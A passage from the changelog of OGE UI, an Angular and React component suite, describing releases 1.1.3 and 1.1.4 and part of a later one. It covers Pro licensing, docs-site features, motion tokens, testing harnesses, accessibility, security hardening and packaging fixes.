  transport). Docs at `/components/ai` run on an offline demo model.

### OGE UI Pro licensing — `@oge-ui/core`, the six commercial families (Angular, React, engines)

- **Buy and register a license.** OGE UI Pro — Pivot Grid, Gantt, Scheduler,
  Kanban, Charts and BPMN in both render layers — is $299 per developer per
  year with a perpetual fallback: a key covers every release published while
  it is current, forever. Buy on [ogeui.com/license](https://www.ogeui.com/license),
  retrieve the key at `/license/claim`, and register it once with
  `ogeSetLicenseKey('OGE1.…')` before bootstrapping (ADR 0004).
- **Offline check, never a block.** Keys are Ed25519-signed and verified in the
  browser with no network call. Without a valid key on a production host a
  Pro component still works in full; the page logs one console warning per
  family and shows a small "OGE UI Pro — unlicensed" corner link. Localhost,
  `*.local`, `*.test`, file URLs, StackBlitz / CodeSandbox and jsdom /
  happy-dom test runs never show it.
- New in `@oge-ui/core`: `ogeSetLicenseKey`, `ogeLicenseStatus`,
  `ogeGetLicenseInfo`, `ogeIsLicenseExemptHost` and the key helpers; each
  commercial engine exports its `ogeCheck<Family>License()` hook, which the
  family's components call. `@oge-ui/bpmn-engine` now depends on
  `@oge-ui/core`.
- The commercial READMEs and docs pages no longer say "no watermark, no
  runtime license checks".

### Docs site — search and sharing

- Unknown URLs now answer **404** with a `noindex` not-found page instead of a
  200 copy of the home page; hashed scripts and stylesheets are cached for a
  year.
- Share cards: every page shares a 1200×630 screenshot card (one per flagship
  family) instead of the 1 MB logo; titles stay within 60 characters; the
  home page and the data grid page carry descriptive headings; the
  structured data names the MIT and Pro offers separately.
- Showcase demos format money in US dollars.

## 1.1.4 — 2026-10-10

The docs site wave and the technical-debt pass: Ctrl/⌘K search, `/changelog` and `/bundle-size`, guides with a WCAG 2.2 conformance report and a versioning policy, the design-token reference and ThemeBuilder (plus `tokens.json` in `@oge-ui/core`), Open in StackBlitz, `@oge-ui/<package>/testing` harnesses and React Testing Library helpers; cross-browser and accessibility fixes from the first full nightly matrix, Gantt RTL, measured rotated chart labels, pivot `headerFormat`, hoverable tooltips and dependency updates — plus motion tokens with enter animations across the suite, a redesigned docs sidebar with a responsive layout and mobile drawer, and a security pass closing the code-scanning alerts (linear-time parsers, property-based fuzzing).

### Security hardening (code scanning) — `@oge-ui/core`, `@oge-ui/behavior`, `@oge-ui/charts-engine`, `@oge-ui/bpmn-engine`

- **No polynomial-time regular expressions on library input.** Number
  parsing in grid paste and the CSV formula guard, splitter sizes, grid
  export column widths, `rgb()`/`hsl()` colour parsing, form and editor
  email detection, the editor's `!important` colour stripping, signature
  metadata, BPMN SVG size and fill-series text splitting were rewritten so
  that long crafted strings (`'0'.repeat(50_000)`, long dotted or blank runs)
  are handled in linear time. Accepted and rejected inputs are unchanged,
  with regression specs on pathological input.
- **Chart print** passes only `portrait` / `landscape` into the print
  stylesheet, whatever a caller sets as `orientation`.
- Tooling: tag stripping in the docs generators repeats until stable, markdown
  table cells and demo templates escape backslashes, the CSP check matches
  `</script >`, and the size / downloads scripts read their JSON without an
  exists-then-read race. `handlebars` (dev-only, via verdaccio) is overridden
  to 4.7.10, and the release workflow asserts the bundled npm instead of
  installing an unpinned global one.

### Motion tokens and enter animations — all styled packages (Angular and React share the stylesheets)

- **Motion tokens** in the default theme: `--oge-motion-duration-fast` /
  `-base` / `-slow` (120 / 200 / 300ms) and `--oge-motion-easing-standard` /
  `-emphasized` / `-decelerate` / `-accelerate`. Every transition and enter
  animation in the component stylesheets now reads them (about 390 raw
  durations and curves replaced), so `:root { --oge-motion-duration-fast: 0ms }`
  or a slower brand curve retimes the whole suite. They appear in the token
  reference, the ThemeBuilder presets and `@oge-ui/core/tokens.json` (DTCG
  `duration` / `cubicBezier`).
- **New enter motion**, CSS only and switched off under
  `prefers-reduced-motion`: the check box mark pops in, the radio dot grows
  from the centre, a field's validation message settles in, tag box / tree
  select / multi-column combo tags and chip-list chips pop in, alerts slide in
  when shown, the grid / tree list sort arrow fades in along its direction
  (and the tree list expander's hover is eased), the content-fitted tab ink
  grows from the label's centre, and floating windows fade in where they are
  placed.
- **Softer surfaces**: popups, popovers, the modal panel, the action sheet and
  the adaptive bottom sheet enter on the emphasized curve; the modal panel
  lifts over 200ms instead of 120ms.
- No exit animations were added: removal stays synchronous, so focus return,
  `inert` and DOM-based tests are unaffected. No public API changed.

### Docs site — sidebar redesign and responsive layout

- **Sidebar**: every section is a disclosure button (`aria-expanded` /
  `aria-controls`, collapsed panels `inert`) led by its family's icon, with a
  rail and accent bar marking the current page (`aria-current="page"`),
  soft hover layers, a "Pro" badge on the commercial families (from
  `tools/commercial-families.json`) and a family count with a "View all" link
  to the gallery. What you open or close is remembered across visits. The
  filter now also matches section titles, shows matches inside collapsed
  families, says when nothing matches (with a way into the full search) and
  clears on Escape. The list scrolls on its own, keeps the current page in
  view after every navigation, and the theme select sits in its footer
  wherever the header has no room for it. Light, dark and high-contrast
  palettes, forced colors and reduced motion are covered.
- **Responsive**: below 1024px the sidebar becomes an off-canvas drawer
  behind a menu button in the header — focus moves in and is trapped, the
  page behind is `inert` and does not scroll, and Escape, the backdrop, the
  close button or any navigation closes it. The header reflows per
  breakpoint (it overflowed by up to 350px between 768px and 1279px), phones
  get 16px gutters and 44px touch targets in the navigation, API tables keep
  readable columns and scroll inside their labelled region, and the token
  reference no longer widens the page on phones (its screen-reader labels
  escaped the table's scroll box).
- **API tables decode their entities**: names, types and defaults stored
  HTML-escaped in the api-data files showed `Promise&lt;void&gt;` literally;
  they now read `Promise<void>`.

### Testing harnesses (W6e) — `@oge-ui/grid`, `@oge-ui/inputs`, `@oge-ui/overlay`, `@oge-ui/tabs`, `@oge-ui/react-grid`, `@oge-ui/react-inputs`, `@oge-ui/react-overlay`, `@oge-ui/react-tabs`

- **Angular CDK component harnesses** in new `/testing` secondary entry points,
  each with `static with(filters)` predicates and specs that drive the real
  component through `TestbedHarnessEnvironment`:
  - `@oge-ui/grid/testing` — `OgeGridHarness` (column captions, rows and
    cells as text, `sortBy` / `getSortDirection` from `aria-sort`, filter-row
    `setFilter`, the pager, row and select-all selection, F2 `editCell`) and
    `OgeGridRowHarness`. Also proven in a zoneless TestBed.
  - `@oge-ui/inputs/testing` — `OgeTextBoxHarness`, `OgeNumberBoxHarness`,
    `OgeSelectBoxHarness` (open / close, options, `selectOption(text)`) and
    `OgeDateBoxHarness` (typed dates, calendar navigation, `selectDay`), with
    value, label, disabled / readonly / required / invalid state and the
    error and hint texts.
  - `@oge-ui/overlay/testing` — `OgeModalHarness`: open state, title, role,
    content, action buttons (footer or alert / confirm / prompt), close via
    ✕, Escape or backdrop; a content container for harnesses inside the
    panel, and `documentRootLoader` finds `OgeModalService` dialogs.
  - `@oge-ui/tabs/testing` — `OgeTabsHarness` for `oge-tab-panel` and
    `oge-tabs`: labels, the selected tab, selecting by label or index, key
    presses,
    disabled and closable tabs, the visible panel.
  - `@angular/cdk` is an **optional peer** of the four packages, imported only
    by the testing entries (a workspace devDependency, pinned to the Angular
    version); no main entry imports a testing entry, checked in the built FESM.
- **React Testing Library helpers** in `/testing` subpaths of the React
  packages — `getGrid()`, `getTextBox()` / `getNumberBox()` / `getSelectBox()` /
  `getDateBox()` (plus `getAll*` and a `selectOption()` shortcut), `getModal()`
  and `getTabs()` (plus `selectTab()`) — typed objects with the harnesses'
  member names, synchronous reads and act-wrapped Testing Library events.
  `@testing-library/dom` is an optional peer of the four packages, imported
  only by the testing entries.
- **React grid:** F2 and Enter on a focused cell now open its editor in cell
  and batch mode, as on the Angular grid (`(keydown.f2)` / `(keydown.enter)`)
  and the React tree list; React had only the pointer path.
- **Docs:** the Testing guide documents both (entry-point tables, a harness
  spec and an RTL spec over a compiled sample screen) instead of saying
  harnesses are not shipped; every harness and helper has API-reference rows
  on its family's API page, and `docs-tools:parity` pairs each harness block
  with its React helper block.

### Fixes — BPMN drop, high-contrast accent, scheduler print CSP, docs skip link, tooltip hover

- **BPMN drag re-parenting commits what the highlight showed**
  (`@oge-ui/bpmn-engine`, both layers). The drop no longer runs a second
  container hit test at release: it commits the target the last pointer move
  resolved — the one `dropContainerId` highlights — and only against the model
  that move saw; if the diagram changed under the gesture (an undo, an import,
  an app command) the release commits nothing instead of a plain move the
  preview never showed. The intermittent CI failure of
  `bpmn-g5b.spec.ts` was in the test's keyboard step, not the drop: it chose
  "Move to" while the shared properties panel still rendered the previously
  selected task (already in the sub-process), a no-op; the test now waits for
  the panel to show the newly selected task.
- **High-contrast theme on a dark page** (`@oge-ui/core` themes, docs). The
  palette is a light-surface one — its accent is 9.5:1 on its own white
  surface — but components without a background (tabs, text and outlined
  buttons, links) painted it on the docs' near-black chrome (the "dark blue
  on black" visual baseline). The theme header now says so, `themes.spec.ts`
  checks the accent at ≥ 7:1 on every high-contrast surface it is drawn on and
  that the theme stays light, and the docs render light while the
  high-contrast theme is active (the light/dark switch is marked unavailable
  and keeps the stored mode).
- **Tab strips no longer call `scrollIntoView`** (`@oge-ui/tabs`,
  `@oge-ui/react-tabs`, new `scrollTabIntoStrip` in `@oge-ui/behavior`).
  Keeping the selected tab visible scrolled every ancestor too — a strip below
  the fold scrolled the page on load — and Chromium moves the page's
  sequential-focus starting point to a `scrollIntoView` target, so the first
  Tab on a page with tabs landed after the last tab strip.
- **Scheduler `print()` under a nonce-only `style-src`**
  (`@oge-ui/scheduler-engine`, `@oge-ui/scheduler`,
  `@oge-ui/react-scheduler`). The print sheet added to the print frame now
  carries a CSP nonce: `print({ nonce })`, else Angular's `CSP_NONCE`, else the
  nonce of the page's own nonce'd style or script elements.
- **Tooltips meet WCAG 1.4.13** (`@oge-ui/behavior` `OgeTooltipCore`,
  `@oge-ui/overlay`, `@oge-ui/react-overlay`, the grid overflow hint in both
  layers). The bubble is hoverable — moving the pointer from the trigger onto
  it within the hide delay keeps it open (`bubblePointerEnter()` /
  `bubblePointerLeave()`) — and Escape pressed anywhere dismisses it, not only
  on the focused trigger. It stays non-interactive (nothing in it takes
  focus) and still never joins the Escape stack.
- **Deprecated-message warnings give the right advice**
  (`warnOgeDeprecatedMessage`, `@oge-ui/core`): the text no longer tells every
  key to become an ICU plural branch; it names the replacement and takes an
  optional per-key hint (`rowsSuffix` → write the whole text into
  `pagerInfo`).
- **Docs site: "Skip to content"** is the first focusable element of the
  shell in both framework modes; Enter moves focus to the main region
  (`tabindex="-1"`) without a navigation.
- Docs: `SECURITY.md` now states the tested strict policy (nonce'd `<style>`
  elements plus `style-src-attr 'unsafe-inline'`, no `'unsafe-inline'` in
  `style-src`); the conformance report rates 1.4.13 "Supports"; pivot's
  deprecated `OGE_PIVOT_FIELD_DRAG_TYPE` / `OgePivotDragLike` say "since
  1.1.2" (1.2 was never released).

### Docs site — guides, accessibility conformance, versioning policy (W6b)

- **A Guides section** (`/guides`, its own sidebar group), every page
  following the Angular / React switch and every code sample compiled by
  `docs-tools:typecheck` or listed as a fragment:
  - **Angular SSR, hydration and zoneless** — `withEventReplay()`, the
    `BEFORE_APP_SERIALIZED` fold that Angular 22.2 needs for projected
    `<oge-tab>` / `<oge-step>` content (NG0509), ids, `LOCALE_ID`, time zones,
    browser-only work and zoneless apps, each claim linked to its test.
  - **Next.js App Router** — what a Server Component can render directly,
    function props in client modules, providers, server rendering with
    `loadSync`, `locale` on the server, `next/dynamic` for heavy families.
  - **Vite, Angular CLI and Nx** — install, stylesheets and themes, `ng add`
    and its Nx fallback, the setup facts every toolchain shares.
  - **Testing** — TestBed and React Testing Library recipes, stable
    selectors, the jsdom gaps (canvas, `createObjectURL`, `ResizeObserver`,
    `matchMedia`, pointer events) and Playwright tips. Component harnesses
    are not shipped yet and the page says so.
  - **Performance** — virtualization settings and defaults per family, the
    four data sources, `loadSync`, `@defer` / lazy exports, and entry-point
    sizes read from `tools/size-budgets.json`.
  - **CSP and Trusted Types** — the strict policy `strict-csp.spec.ts`
    serves, nonces, the `oge-ui#editor` / `oge-ui#bpmn` policies, the URL and
    rich-text sanitizers, and what the strict run does not cover yet.
  - **Headless engines** — `@oge-ui/core`, `@oge-ui/behavior` and the
    commercial `*-engine` packages used directly, with the licence note.
  - **Accessibility** — WAI-ARIA pattern per family, keyboard maps generated
    from the API reference data (`pages/guides/generated/keyboard.json`,
    written by `docs-tools:llms`), screen-reader behaviour, forced colors,
    reduced motion, RTL and the axe gates.
  - **Accessibility conformance report** — WCAG 2.2 A and AA in the VPAT 2.5
    format, self-assessed: 55 criteria with Supports / Partially Supports /
    Not Applicable and a remark naming the test behind each claim.
  - **Versioning and deprecation** — lockstep versions, what a 1.1.x release
    may change, how deprecations are announced, supported versions and end
    of life, the CI gates and ADRs behind the promise.
- Guides are listed in `llms.txt` under their own heading, their snippets
  land in `llms-full.txt`, and their headings are in the Ctrl/⌘K search. All
  pages are lazy; the docs site's initial bundle grew by about 1.2 kB (gzip)
  for the sidebar entries and SEO descriptions.

### Docs site — Open in StackBlitz (W6d)

- **Every demo opens as a runnable project**: the code view of each demo card
  has an **Open in StackBlitz** button. Angular demos become a minimal
  standalone Angular CLI app (`@angular/build`, zoneless bootstrap, the demo
  as `src/app/app.component.ts`); React demos a Vite + React + TypeScript app
  (the demo as `src/App.tsx`, the stylesheets of every `@oge-ui/react-*`
  package it renders through imported once in `main.tsx`). Every `@oge-ui/*`
  dependency is pinned to the release the site documents, the toolchain to the
  versions the suite is built and tested with; export demos bring their
  optional `exceljs` / `jspdf` peers. A project that uses a commercial family
  says in its README that it is free for evaluation and development.
- Submitted through StackBlitz's form-POST API in a new tab — no SDK, nothing
  requested before the click, and the builder is a lazy chunk (preloaded on
  hover/focus so the new tab is never popup-blocked). The site CSP now allows
  `form-action 'self' https://stackblitz.com`.
- Tooling: `npx nx run docs-tools:stackblitz-check` (CI) builds the project of
  every demo and fails on a relative import the project does not ship, a bare
  import its `package.json` lacks, an `@oge-ui/*` version other than the
  release, or a commercial project without its licence line; it also fails
  when the button and `docs-tools:typecheck` disagree about what is a
  complete demo. `--write <dir> --demo <name>` writes one project to disk to
  try it. `docs-tools:csp-check` fails when `form-action` drops StackBlitz.

### Docs site — token reference, ThemeBuilder, DTCG tokens (W6c)

- **`/getting-started/tokens`**: every `--oge-*` design token in one table —
  default, dark, high-contrast, Tailwind and Bootstrap values with colour
  swatches (computed tints resolved per theme), the category (colour, spacing,
  radius, typography, elevation, z-index, component) and the packages whose
  stylesheets read it. Filter by text or category, copy a name, link to any
  row (`#oge-accent`). Generated at build time from `_tokens.scss` and
  `themes/*.css`, so it cannot drift from what ships. Tokens are also a
  **Tokens** group in the Ctrl/⌘K search.
- **`/getting-started/theme-builder`**: start from Default, Dark, High
  contrast, Tailwind or Bootstrap; edit accent, background, surface, text,
  muted, border and the severity colours with OGE's own colour box, plus
  radius, density and font; watch a live preview of real components (buttons,
  select box, date box, tabs, grid, toasts). WCAG AA contrast is checked as
  you edit (text on surfaces, accent text, text on accent and severity
  fills). Export as `:root` CSS, a scoped `[data-oge-theme='…']` theme (with
  the derived tints re-declared) or DTCG JSON — copy or download. The state is
  kept in the URL (shareable link) and on the device. The tokens are shared by
  both render layers, so the theme styles React identically.
- **`@oge-ui/core/tokens.json`**: the light, dark and high-contrast themes in
  the Design Tokens Community Group format (2025.10 — `$value` / `$type`,
  sRGB colour objects with a `hex` fallback, `{ value, unit }` dimensions,
  aliases kept as aliases, computed tints with their CSS in `$extensions`),
  for design tools and token pipelines. Also served at
  `https://www.ogeui.com/tokens.json`.
- Tooling: `tools/docs-tools/lib/tokens.mjs` generates the table data, the
  builder presets and `tokens.json` through `npx nx run docs-tools:llms`;
  `llms-check` fails when a token, a theme or a package's token usage changes
  without regenerating. Both pages are lazy; the docs site's initial bundle
  grew by about 0.3 kB (gzip) for the two sidebar entries and the search
  group.

### Cross-browser fixes — `@oge-ui/behavior` (grid / tree list, both layers), `@oge-ui/core` (themes), `@oge-ui/layout`, `@oge-ui/navigation`, `@oge-ui/inputs`, `@oge-ui/forms`, `@oge-ui/kanban`, `@oge-ui/gantt`

- **A million-row grid scrolls to its last row in every browser.** The
  virtual body was laid out at rows × row height; past an engine's element
  height cap that broke — Firefox (~17.9M px) dropped the height outright,
  so the 1M-row remote grid could not scroll beyond its first screen, and
  Chromium / WebKit clamp at 2^25 px, leaving the last ~70k rows
  unreachable. Above 15M px the body is now compressed and scroll positions
  are scaled into the row space (window, row placement, `scrollRowIntoView`,
  scroll anchoring) — Angular and React grids and tree lists alike.
- **AA contrast for labels on soft fills.** Avatar and chip-avatar
  initials (`--oge-avatar-fg`, every theme), the pressed toolbar toggle and
  open toolbar menu button, the gantt toggle, the active drawer item, the
  colour-gradient contrast badges, the validation summary title and the
  kanban WIP count now use the accent / severity colour deepened a fifth
  toward the text colour (4.24–4.48:1 → ≥ 5:1); the WIP limit no longer
  drops below 3:1 through an extra opacity.
- **A disabled field's hint stays readable** — it is usually the reason
  the field is disabled; it was dimmed with the field to 2.3:1.
- Docs demos: dimmed text inside components uses `--oge-muted-color`, the
  scheduler drag-in backlog is a button group (not a `<ul>` of
  `role=button` items), the vertical-grouping scheduler demo keeps 30-min
  appointments at a 24px target, and the React accordion demos keep clear
  space under their checkboxes.
- Tests: the WebKit-only failures (SVG text geometry, mid-transition
  colours, key presses racing focus), the infinite-scroll skeleton race,
  the axe crawl racing the header's deferred selects, and the visual
  regression spec's locators (every shot used to time out) are fixed;
  `node tools/e2e/visual.mjs --local` dry-runs the shots without Docker.

### Docs site — search, changelog, bundle size (W6a)

- **Search the docs with Ctrl/⌘K** (or `/`, or the header's search button).
  One palette finds pages, section headings and every API member — inputs,
  outputs, props, methods and types from the API reference tables — grouped
  into Pages / Sections / API and ranked prefix first, then word start, then
  substring. Results for the framework you are reading come first; the rest
  say which layer they are in, and opening one switches the site to it.
  Arrow keys, Enter and Escape follow the WAI-ARIA combobox pattern; recent
  picks are remembered on the device. The palette and its index load only
  when you first open it; the docs site's initial bundle grew by about 1 kB
  (gzip) for the button and the shortcuts.
- **`/changelog`**: this file, rendered on the site with a link per release
  and per change group; the sidebar and footer version badges open it.
- **`/bundle-size`**: the gzip size of every published entry point — the
  baseline CI enforces — grouped by package, marked MIT or commercial,
  sortable and filterable, with how the budgets are enforced.
- Tooling: the search index (`apps/dev-app/public/search-index.json`) is
  generated by `npx nx run docs-tools:llms` and checked by `llms-check`; the
  ADR 0003 commercial list moved to `tools/commercial-families.json`, read by
  both the license-boundary gate and the bundle-size page.

### Leftovers — Gantt RTL, rotated chart labels, pivot header format, audit

- **Gantt: the context menu and the drawn exports mirror in RTL**
  (`@oge-ui/gantt-engine`, `@oge-ui/gantt`, `@oge-ui/react-gantt`). The
  built-in context menu opens from the inline-start edge — towards the left of
  the pointer in RTL — and now runs the APG menu keys (Up/Down/Home/End,
  Escape); the arrow pointing back towards the row (Left in LTR, Right in
  RTL) closes it and returns focus to the row (`ganttMenuKeyCommand`).
  Shift+F10 / the ContextMenu key opens it from a focused row.
  `getExportData()` carries `rtl`: the PNG and PDF builders mirror the picture
  (title column on the right, timeline right to left, right-aligned text) and
  the Excel builder writes a right-to-left sheet; each takes an `rtl` option
  that overrides it. MS Project XML is direction-neutral data and is
  unchanged.
- **Charts: measured axis labels, exact overlap on rotated charts**
  (`@oge-ui/charts-engine`, `@oge-ui/charts`, `@oge-ui/react-charts`). Both
  render layers measure argument labels in the chart's own svg
  (`createChartLabelMeasure`; the character estimate before the first render,
  in SSR and in jsdom), so `label.overlap` decides on real text boxes in both
  orientations. On a rotated chart's vertical argument axis a label wider than
  the side band wraps (up to three lines, the last ellipsized, centred on its
  tick), `hide` / `skip` compare the real line boxes and `stagger` alternates
  two columns instead of falling back to `skip`. New "Rotated labels" demo.
- **Pivot: `headerFormat` for member headers** (`@oge-ui/pivot-engine`,
  `@oge-ui/pivot`, `@oge-ui/react-pivot`). A row / column field's
  `headerFormat` — a function or a declarative `OgeValueFormat` — writes its
  member headers and wins over `format` there, which keeps formatting the
  field's cells when it is dragged into the data area. A date format on a
  date-grouped field names the bucket (`{ type: 'date', pattern: 'MMMM' }`
  turns month `1` into `January`, `Ocak` in tr-TR). Headers, label filters,
  the chart adapter, remote members without a server `text` and the
  Excel / PDF / CSV exports read the same text.
- **Audit.** `http-cache-semantics` 4.3.0 (2026-10-04) patches
  GHSA-ch52-4w7c-c8xp, so a targeted `overrides` entry replaces its allowlist
  entry. `braces` still has no release above 3.0.3 (GHSA-vfj7-8cjw-p6xm); its
  entry was re-checked and extended to 2026-12-06.

### Docs site

- **Framework-neutral titles, descriptions and copy.** The site, its page titles, meta descriptions, home and getting-started copy, the README and the `llms.txt` summary now present OGE as one suite for Angular and React; a page only one layer covers (the router-driven demos) keeps its framework in the title.

## 1.1.3 — 2026-10-07

Forty-five packages, including the new MIT `@oge-ui/editor` and `@oge-ui/react-editor`. New components (layout and feedback, inputs, charts, carousel / list / tile layout, rich-text editor), overlay / navigation / BPMN depth, scheduling depth and time zones, ready-made translations, SSR and hydration proof, release and packaging gates, and the cross-browser test matrix.

### Leftover fixes — form editor types, list box reordering, transfer list, header, API reports

- **Forms: seven new editor types** (`@oge-ui/forms`, `@oge-ui/react-forms`,
  `@oge-ui/behavior`). `editorType` now also takes `rating`, `otpInput`,
  `signaturePad`, `listBox`, `transferList`, `mention` and `richText` (the
  `@oge-ui/editor` rich-text editor). The rating and the signature pad are bare
  controls, so the form draws their label and error; the others keep their
  own. New curated `editorOptions`: `precision`, `length`, `masked`,
  `signatureFormat`, `selectionMode`, `height`, `sourceTitle`, `targetTitle`
  and `trigger`. The heavier editors load only when an item uses them:
  Angular renders them inside `@defer`, React loads `@oge-ui/react-editor`
  with `React.lazy`. Both forms packages gain a dependency on their layer's
  editor package (MIT).
- **List box reordering** (`@oge-ui/inputs`, `@oge-ui/react-inputs`,
  `@oge-ui/behavior`). `allowReordering` on `oge-list-box` / `<OgeListBox>`:
  Alt+↑/↓ moves the focused option, a pointer drag drops it before or after
  another (touch after a long press), through the cancelable `reordering` →
  `reordered` pair and a live announcement (`listBoxReorderedAnnouncement`,
  translated in all ten locale packs). New `reorderItem()` method. The
  transfer list opts in per side (`allowReordering: true | 'source' |
'target'`): one drag reorders inside its own list and still moves over the
  other; reordering the target reorders the value.
- **Transfer list buttons follow the search.** "Move all" is enabled only
  while the filtered view holds a movable item and "move selected" only while a
  selected item is visible — what the buttons actually move. They used to be
  judged on the unfiltered lists.
- **Action sheet: Escape right after opening** (`@oge-ui/overlay`,
  `@oge-ui/behavior`). An Escape pressed in the frame between `open()` and the
  sheet rendering was lost; the sheet now joins the Escape stack the moment it
  opens (`OgeActionSheetCore.arm()`, new), and its `open()` promise resolves
  with `null`.
- **React tree list and grid: the initial filter loads once**
  (`@oge-ui/react-tree-list`, `@oge-ui/react-grid`). `filterValue` /
  `defaultFilterValue` used to be applied in an effect after mount, so the
  first render loaded unfiltered and then reloaded; it is now part of the first
  synchronous load (the server render shows the filtered rows too). The React
  grid also honours `defaultFilterValue`, which it documented but ignored, and
  no longer reports the initial value through `onFilterValueChange`.
- **List view: focus survives a virtual scroll in plain-list mode**
  (`@oge-ui/layout`, `@oge-ui/react-layout`, `@oge-ui/behavior`). With
  `selectionMode: 'none'` and `virtualScroll`, wheel-scrolling the focused row
  out of the window dropped focus to the page. Focus now waits on the list's
  scroll viewport and returns to the row when it scrolls back; the viewport is
  the list's tab stop while the active row is not rendered.
- **Public API reports** for `@oge-ui/core` and `@oge-ui/behavior`: API
  Extractor reports of every entry point in `tools/api-reports/`, checked by
  `npx nx run @oge/source:api-check` in CI verify after the builds;
  `node tools/api-report.mjs --update` rewrites them for an intended change.
- Docs: at 320px the docs header was ~20px wider than the screen once
  hydrated; below 25rem the framework switch shows only the marks (the words
  stay its accessible names) and the row's padding tightens. The phone-width
  e2e checks now hold the header to 320px, before and after hydration.
- Docs: the home page's component index ends on a full row at every width — a
  closing "Browse all components" tile spans the columns the last row leaves
  free.

### Test matrix, visual regression and coverage (W5b) — `@oge-ui/core` (themes), `@oge-ui/gantt-engine`, `@oge-ui/scheduler`, `@oge-ui/react-scheduler`, `@oge-ui/inputs`

Testing depth, plus the library bugs it surfaced:

- **Browser matrix.** The e2e config gains `firefox`, `webkit`,
  `mobile-chrome` (Pixel 7) and `mobile-safari` (iPhone 14) projects, opted
  into with `OGE_E2E_BROWSERS`; the default run stays chromium. Pull requests
  run an `@smoke` subset (about twenty tests across the families, including
  a touch drag on the phones) on the four new projects; a new nightly
  workflow runs the whole suite on every project, sharded, with
  `failOnFlakyTests` on. Tests that need CDP or Chromium-only permissions
  say so with an explicit `test.skip(browserName !== 'chromium', reason)`.
- **Visual regression.** `toHaveScreenshot` baselines of the main components
  in light, dark and high contrast, in both render layers where React exists
  (`apps/dev-app-e2e/visual`). The browser always runs in the official
  Playwright Docker image (`npm run e2e:visual` / `npm run e2e:visual:update`,
  and the CI `visual` job), so one baseline set holds on every machine.
- **Coverage ratchet.** CI runs the unit tests under V8 coverage, and every
  package's vitest config carries `coverage.thresholds` one point under its
  measured level. Perf-budget specs scale their time budgets under
  instrumentation.
- **Accessibility.** A new `contrast.spec.ts` runs axe `color-contrast` over
  the components (light and dark) on the representative pages, the
  per-route axe crawl (WCAG 2.0 A – 2.2 AA tags, components' contrast
  included) runs nightly over every sitemap route, and a token unit test
  holds the default and dark palettes to AA.
- **Property-based engine specs** (seeded generator, no new dependency):
  pivot totals equal the sum of their cells, gantt scheduling honours every
  link and is a fixpoint, BPMN import → export → import is stable.

Fixed along the way:

- **Gantt: FF / SF links on a work calendar** could leave the successor
  finishing before the link allowed (a dependency conflict right after
  auto-scheduling), and a second scheduling pass then moved it again. The
  forward pass now counts the successor's working days back from the
  required finish and steps to the earliest start whose finish holds.
- **Contrast (tokens, every theme).** `--oge-muted-color` read at 2.6:1 on
  white (pager info, calendar weekdays and other-month days, empty states,
  toolbar text buttons, scheduler hour labels) — now `#636b78` (≥ 4.7:1 on
  every light surface); dark `#9ca3af`; Tailwind theme `slate-500`. White on
  the success and warning fills read at 3.2–3.3:1 — `--oge-success` is now
  `#15803d`, `--oge-warning` `#b45309` (Tailwind theme: the `-700` shades).
  The selected toggle-group item's accent label on its soft fill rose from
  4.3:1 to AA.
- **Scheduler.** The primary "New" toolbar button rendered its white label on
  the transparent toolbar pill (1.1:1); it keeps its accent fill now. Text on
  accent fills (active view, today markers, primary buttons) follows
  `--oge-severity-contrast` instead of a hard-coded white, so the dark theme's
  light accent gets dark text. Timeline bars painted in an appointment colour
  pick a readable label colour, as the other chips already did (both layers).

### SSR follow-ups — editor surface, React grid first page, phone-width fixes — `@oge-ui/behavior`, `@oge-ui/core`, `@oge-ui/editor`, `@oge-ui/react-editor`, `@oge-ui/react-grid`, `@oge-ui/react-tree-list`

Closes the gaps the W5a SSR proof listed:

- **The rich-text editor server-renders its document** (both layers). The
  editing surface used to be empty in the server markup. Angular now builds
  it on the server from the model with the same `createElement` routine the
  browser uses (`OgeEditorCore.renderTo`, new), and the browser's editor
  **adopts** every server-built block that matches its model instead of
  rebuilding it. React renders the first surface as React elements from the
  same render tree, then hands it to the editor machine after mount, before
  the first paint. Hydration matches in both layers, under StrictMode too,
  and there is still no `innerHTML` or `dangerouslySetInnerHTML`.
- **The editor reads HTML on a server.** Where `DOMParser` is missing (Node),
  the bound value, `ogeSanitizeEditorHtml()` and `ogeEditorHtmlLength()` used
  to keep only the text. They now go through the editor's own small,
  environment-independent tokenizer, which feeds the same allow-list walker,
  so formatting survives. `OgeEditorParseOptions.parser: 'portable'` (new)
  forces that tokenizer in the browser as well; the React adapter loads its
  initial value this way so the server and the hydrating browser hold the
  same model. The XSS corpus also runs through the portable tokenizer.
- **The React grid and tree list server-render their first page.** An
  in-memory array, or any source with the new optional
  `DataSource.loadSync()` (`ArrayDataSource` implements it), is loaded during
  the first render with the option props (paging, initial sort and grouping,
  summaries) already applied, through `OgeGridDataCore.syncNow()` (new). The
  mount effect adopts that same source, so nothing reloads and no loading
  state flashes. Remote and lazy sources still load after mount.
- `OgeGridDataCore.setSource()` given the source it already holds now keeps
  that source's push subscription; it used to drop it.
- Docs: the deferred header selects' placeholders ignored `max-sm:hidden`
  (an unlayered rule beat the utility), so every prerendered page was 214px
  too wide on phones until hydration. A phone-width check of the server HTML
  with JavaScript off (`ssr/phone-width.spec.ts`) and a wider route list in
  `visual-states.spec.ts` now guard this. The transfer list and the other
  W8a–W8e component pages were checked at 390px in both frameworks and none
  of them overflow.
- Docs: the tag box avatar demos use PNG files (`/avatars/*.png`) instead of
  SVG `data:` URLs, which `sanitizeResourceUrl` rightly rejects, so the React
  demo shows them again. The Angular and React demos use the same data.

### Release and packaging gates (W5c)

The npm payloads (`dist/packages/**`) are now checked before they can ship,
and the packaging defects the checks found are fixed.

- **Fixed — rollup packages** (`@oge-ui/core`, `@oge-ui/behavior`,
  `@oge-ui/locales` and the six `*-engine` packages): the `import` condition
  pointed at `index.esm.js`, an ES module inside a package without
  `"type"`, so Node loaded it as CommonJS (a `MODULE_TYPELESS_PACKAGE_JSON`
  warning and a re-parse on Node ≥ 22, a syntax error on older Node). Each
  entry is now `{ types, module, default }`: bundlers take the ESM build
  through `module`, Node takes the CommonJS build, and the types match
  both. `@oge-ui/core` gains an `exports` map (`.`, `./themes/*`,
  `./llms.txt`, `./package.json`); every package exports `./package.json`.
- **Fixed — React packages** (all eighteen `@oge-ui/react-*`): the single
  `.d.ts` tree described the CommonJS entry as ESM ("masquerading as ESM")
  and used extension-less relative imports that do not resolve under
  `node16` / `nodenext`. The build now writes explicit `.js` specifiers
  and a `.d.cts` twin (`tools/react-package/dual-types.mts`), and the
  exports map carries `import.types` / `require.types` separately.
- **`package-check`** (`tools/package-check.mjs`): `publint` and
  `@arethetypeswrong/cli` on every publishable package (Angular Package
  Format packages are checked ESM-only by design); by-design findings go in
